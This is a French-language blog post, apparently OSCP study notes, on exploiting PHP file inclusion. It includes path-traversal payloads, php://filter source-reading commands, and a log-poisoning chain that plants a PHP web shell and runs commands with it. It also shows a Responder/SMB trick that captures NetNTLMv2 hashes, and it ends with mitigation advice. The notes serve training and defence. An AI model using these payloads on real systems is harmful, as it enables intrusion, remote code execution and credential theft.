---
lang: fr
title: "Inclusion de fichiers : de la lecture à l'exécution de code"
permalink: /posts/file-inclusion-from-reading-to-execution/
date: 2026-12-27 09:20:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, lfi, rfi, php]
description: "Distinguer traversée de répertoires et inclusion, lire le code source, et vérifier quelles conditions permettent vraiment d'exécuter du code."
---

## Quand l'utiliser

Quand un paramètre ressemble à un nom de fichier ou à un chemin : `page`, `file`, `lang`, `template`, `view`, `download`. La première question est ce que l'application fait du fichier.

## Commandes rapides

Cherchez un fichier toujours lisible :

```text
?page=../../../../../../etc/passwd
?page=/etc/passwd
?page=....//....//....//....//etc/passwd
?page=..%252f..%252f..%252f..%252fetc%252fpasswd
?page=C:/Windows/win.ini
```

Lisez le code PHP au lieu de l'exécuter. Essayez avec et sans l'extension, car l'application ajoute peut-être `.php` elle-même :

```bash
curl -s "http://10.10.10.10/index.php?page=php://filter/convert.base64-encode/resource=config" | grep -oE "[A-Za-z0-9+/=]{40,}" | base64 -d
curl -s "http://10.10.10.10/index.php?page=php://filter/convert.base64-encode/resource=config.php"
```

Testez beaucoup de chemins et d'encodages d'un coup :

```bash
ffuf -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -u "http://10.10.10.10/index.php?page=FUZZ" -ac
```

## Comment ça marche

Deux failles différentes donnent le même premier résultat :

| | Traversée de répertoires | Inclusion de fichiers |
|---|---|---|
| Fonction typique | `readfile`, `file_get_contents`, `send_file` | `include`, `require` |
| Le contenu est | affiché | **exécuté** s'il contient du PHP |
| Langages | tous | surtout PHP |
| Comment distinguer | un fichier `.php` montre son code | un fichier `.php` montre son résultat |

La traversée seule n'exécute rien, mais lire suffit souvent : fichiers de configuration, clés SSH, et le code source qui donne le reste.

### Quoi lire

| Système | Fichiers |
|---|---|
| Linux | `/etc/passwd`, `/proc/self/cmdline`, le fichier d'hôte virtuel du site, `.env`, `config.php`, `~/.ssh/id_rsa` |
| Windows | `C:/Windows/win.ini`, `web.config`, `applicationHost.config`, `C:/Windows/Panther/Unattend.xml` |

Partez de ce que vous savez. Le fichier d'hôte virtuel donne la racine web, la racine web donne le code, et le code donne le nom des autres fichiers.

### Quand une inclusion peut exécuter du code

| Méthode | Condition |
|---|---|
| Fichier envoyé | l'application enregistre un fichier à vous, même une image, et vous connaissez son chemin |
| Fichier de journal | le compte web peut lire le journal |
| Session PHP | vous contrôlez une valeur enregistrée dans la session |
| `data://`, `php://input`, URL distante | `allow_url_include=On`, désactivé par défaut |
| Chaîne de filtres PHP | votre entrée est prise en entier, sans rien devant |

Avec un journal lisible, la requête écrit le code et l'inclusion l'exécute :

```bash
curl -s -A '<?php system($_GET["c"]); ?>' http://10.10.10.10/
curl -s "http://10.10.10.10/index.php?page=/var/log/nginx/access.log&c=id"
```

Les paquets Debian et Ubuntu laissent en général les journaux Nginx lisibles par le compte web, alors que ceux d'Apache sont réservés au groupe `adm`. Envoyez la charge **une seule fois**, avec une syntaxe correcte : une erreur PHP laissée dans le journal casse toutes les inclusions suivantes de ce fichier.

### Sur un serveur Windows

Un chemin vers un partage SMB fait s'authentifier le serveur auprès de vous. On obtient une réponse NetNTLMv2 à casser ou à relayer, même sans exécution de code :

```bash
sudo responder -I tun0
curl -s "http://10.10.10.10/index.php?page=//10.10.14.5/share/x"
```

## Erreurs fréquentes

- **Pas assez de `../`.** En mettre trop ne gêne pas, en manquer échoue en silence.
- **L'octet nul sur un PHP récent.** `%00` ne marche plus depuis PHP 5.3.4. Utilisez un filtre à la place.
- **Tenter l'inclusion distante à l'aveugle.** Lisez d'abord `php.ini`. Une requête qui arrive sur votre serveur sans exécuter de code est une falsification de requête côté serveur (SSRF), pas une inclusion distante.
- **Suivre de vieilles recettes.** `/proc/self/environ` et le journal SSH sont rarement lisibles par le compte web aujourd'hui.

## Détection et atténuation

- Ne jamais construire un chemin à partir d'une entrée utilisateur. Associer un identifiant court à un fichier d'une liste fixe.
- Si un chemin est inévitable, le résoudre puis vérifier qu'il reste dans le dossier prévu.
- Garder `allow_url_include` désactivé, définir `open_basedir`, et stocker les fichiers envoyés hors de la racine web.
- Bloquer le SMB sortant. Alerter sur `../`, `php://` et leurs formes encodées dans les paramètres.

## Références

- [PHP : protocoles et wrappers supportés](https://www.php.net/manual/fr/wrappers.php)
- [Synacktiv : PHP filter chains](https://www.synacktiv.com/en/publications/php-filters-chain-what-is-it-and-how-to-use-it)
- [CWE-98 : PHP Remote File Inclusion](https://cwe.mitre.org/data/definitions/98.html)
